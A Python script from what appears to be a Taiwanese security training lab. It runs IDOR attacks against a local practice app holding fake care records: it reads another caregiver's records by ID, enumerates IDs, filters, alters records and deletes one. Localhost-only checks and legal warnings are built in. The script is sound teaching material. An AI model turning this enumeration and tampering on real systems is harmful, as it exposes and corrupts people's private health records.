"""【法律提醒】未經授權入侵或干擾別人的電腦系統，在台灣觸犯刑法第 36 章「妨害電腦使用罪」。
這裡的攻擊只能打自己電腦上的練習目標；就算是公司自己的系統，也要先取得書面授權、約定範圍和時間。

越權查看的攻擊腳本：照服員 A 用自己的帳號登入，想看、改、刪照服員 B 的照服紀錄。同一支腳本打漏洞版和防護版。
這個單元假設登入本身是安全的（登入代號每次啟動隨機產生），照服員 A 用自己的帳號密碼正常登入。
假設攻擊者已經從別處拿到照服員 B 的紀錄網址（例如 B 分享過的連結），所以 B 的紀錄編號是「知道的」。
用法（只能打本機，其他位址會拒絕執行）：
    uv run python -m app.units.u01_idor.attack --target http://127.0.0.1:8011
"""
import argparse
import contextlib
import sys
from dataclasses import dataclass

from app.fake_data import FAKE_CARE_ACCOUNTS, FAKE_CARE_RECORDS
from app.legal import LEGAL_NOTICE
from app.safety.localhost import Unreachable, UnsafeTarget, check_target, safe_client

LOGIN_HEADER = "X-Lab-User"  # pragma: no mutate（HTTP 標頭不分大小寫）
ATTACKER = "照服員 A"  # 用照服員 A 自己的帳號密碼合法登入，攻擊的是「看到不該看的」
VICTIM = "照服員 B"
TAMPERED = "被照服員 A 改掉了"
_victim = [r for r in FAKE_CARE_RECORDS if r["照服員"] == VICTIM]
# 攻擊者知道的照服員 B 紀錄編號：漏洞版的流水號和防護版的亂數編號都試
VICTIM_FIRST = (str(_victim[0]["流水號"]), _victim[0]["編號"])
VICTIM_LAST = (str(_victim[-1]["流水號"]), _victim[-1]["編號"])
VICTIM_CASE = _victim[0]["個案"]


@dataclass(frozen=True)
class Outcome:
    move: str
    succeeded: bool
    detail: str


def _message(response) -> str:
    """回應裡的「訊息」；不是 JSON 物件時（例如格式不對被拒絕）回應代碼就是訊息。"""
    body = response.json()
    return body.get("訊息", str(response.status_code)) if isinstance(body, dict) else str(response.status_code)


def peek(client) -> Outcome:
    move = "改成照服員 B 的紀錄編號"
    for record_id in VICTIM_FIRST:
        response = client.get(f"/records/{record_id}")
        if response.status_code == 200 and response.json().get("照服員") == VICTIM:
            body = response.json()
            return Outcome(move, True, f"攻擊成功，看到「{body['個案']}」的紀錄「{body['內容']}」")
    return Outcome(move, False, f"被擋下（{_message(response)}）")


def count_others(client, first: int = 1, last: int = 100) -> int:
    """把紀錄編號從 first 試到 last，數偷看到幾筆別人的紀錄。"""
    stolen = 0
    for record_id in range(first, last + 1):
        response = client.get(f"/records/{record_id}")
        if response.status_code == 200 and response.json().get("照服員") != ATTACKER:
            stolen += 1
    return stolen


def sweep(client) -> Outcome:
    stolen = count_others(client)
    return Outcome("紀錄編號從 1 試到 100", stolen > 0, f"偷看到 {stolen} 筆別人的紀錄")


def filter_victim(client) -> Outcome:
    move = "篩選條件指定照服員 B"
    listed = client.get("/records", params={"caregiver": VICTIM}).json()
    others = [r for r in listed if r["照服員"] != ATTACKER] if isinstance(listed, list) else []
    if others:
        return Outcome(move, True, f"攻擊成功，列表出現 {len(others)} 筆「{others[0]['個案']}」的紀錄")
    return Outcome(move, False, "被擋下（列表裡沒有別人的紀錄）")


def tamper(client) -> Outcome:
    move = "修改照服員 B 的紀錄"
    for record_id in VICTIM_FIRST:
        response = client.put(f"/records/{record_id}", json={"內容": TAMPERED})
        if response.status_code == 200:
            return Outcome(move, True, f"攻擊成功，內容被改成「{TAMPERED}」")
    return Outcome(move, False, f"被擋下（{_message(response)}）")


def remove(client) -> Outcome:
    move = "刪除照服員 B 的紀錄"
    for record_id in VICTIM_LAST:
        response = client.delete(f"/records/{record_id}")
        if response.status_code == 200:
            return Outcome(move, True, "攻擊成功，紀錄被刪掉了")
    return Outcome(move, False, f"被擋下（{_message(response)}）")


MOVES = (peek, sweep, filter_victim, tamper, remove)


def describe(outcome: Outcome) -> str:
    return f"{'💥' if outcome.succeeded else '🛡️'} {outcome.move}：{outcome.detail}"


@contextlib.contextmanager
def attack_client(target: str):
    """以照服員 A 的身分登入練習目標（只能連本機）。"""
    with safe_client(target) as client:
        password = FAKE_CARE_ACCOUNTS[ATTACKER]["密碼"]
        response = client.post("/login", json={"帳號": ATTACKER, "密碼": password})
        client.headers[LOGIN_HEADER] = response.json()["登入代號"]
        yield client


def main(argv: list[str] | None = None, out=print) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)  # 練習目標的網址，例如 http://127.0.0.1:8011
    args = ap.parse_args(argv)
    out(LEGAL_NOTICE)
    try:
        check_target(args.target)
    except UnsafeTarget as e:
        out(f"拒絕執行：{e}")
        return 2
    try:
        with attack_client(args.target) as client:
            for move in MOVES:
                out(describe(move(client)))
    except Unreachable:
        out(f"連不上練習目標 {args.target}：請先啟動本機練習環境（docker compose up -d）")
        return 3
    return 0


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")  # Windows 的命令列預設不是 UTF-8
    sys.exit(main())
